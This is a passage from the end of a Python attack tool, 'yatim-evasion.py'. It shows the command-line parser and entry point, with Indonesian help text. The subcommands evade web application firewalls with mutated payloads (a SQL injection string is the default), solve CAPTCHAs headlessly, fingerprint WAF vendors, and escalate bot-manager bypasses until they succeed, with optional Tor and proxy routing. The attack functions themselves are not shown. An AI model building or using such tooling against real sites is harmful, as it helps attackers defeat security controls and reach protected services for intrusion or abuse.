    p = argparse.ArgumentParser(prog="yatim-evasion.py", description="WAF bypass + CAPTCHA headless v1")
    p.add_argument("--threads", type=int, default=3)
    p.add_argument("--timeout", type=int, default=12)
    p.add_argument("--fast", action="store_true", default=True)
    p.add_argument("--proxy", default="")
    p.add_argument("--tor", action="store_true")
    p.add_argument("--json", action="store_true")
    p.add_argument("--dry", action="store_true")
    sub = p.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("evade", help="baterai mutasi WAF headless")
    s.add_argument("--url", required=True)
    s.add_argument("--payload", default="' OR '1'='1")
    s.add_argument("--method", default="GET", choices=["GET", "POST"])
    s.add_argument("--show-blocked", action="store_true")
    _sub_common(s)
    s.set_defaults(fn=cmd_evade)
    s = sub.add_parser("captcha", help="deteksi 30 tipe + solve headless")
    s.add_argument("--url", required=True)
    s.add_argument("--submit", action="store_true")
    _sub_common(s)
    s.set_defaults(fn=cmd_captcha)
    s = sub.add_parser("fingerprint", help="identifikasi vendor WAF (35 signature)")
    s.add_argument("--url", required=True)
    _sub_common(s)
    s.set_defaults(fn=cmd_fingerprint)
    s = sub.add_parser("bypass", help="ladder bot-manager R1-R4 sampai lolos")
    s.add_argument("--url", required=True)
    _sub_common(s)
    s.set_defaults(fn=cmd_bypass)
    s = sub.add_parser("selftest", help="unit tanpa network")
    s.set_defaults(fn=cmd_selftest)
    return p


def main(argv=None) -> int:
    a = build_parser().parse_args(argv)
    if getattr(a, "dry", False) and getattr(a, "cmd", "") in ("evade", "captcha"):
        print(f"[DRY] {a.cmd} {getattr(a, 'url', '')}")
        return 0
    try:
        return int(a.fn(a) or 0)
    except KeyboardInterrupt:
        return 130
    except Exception as e:
        print(f"fatal: {e}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
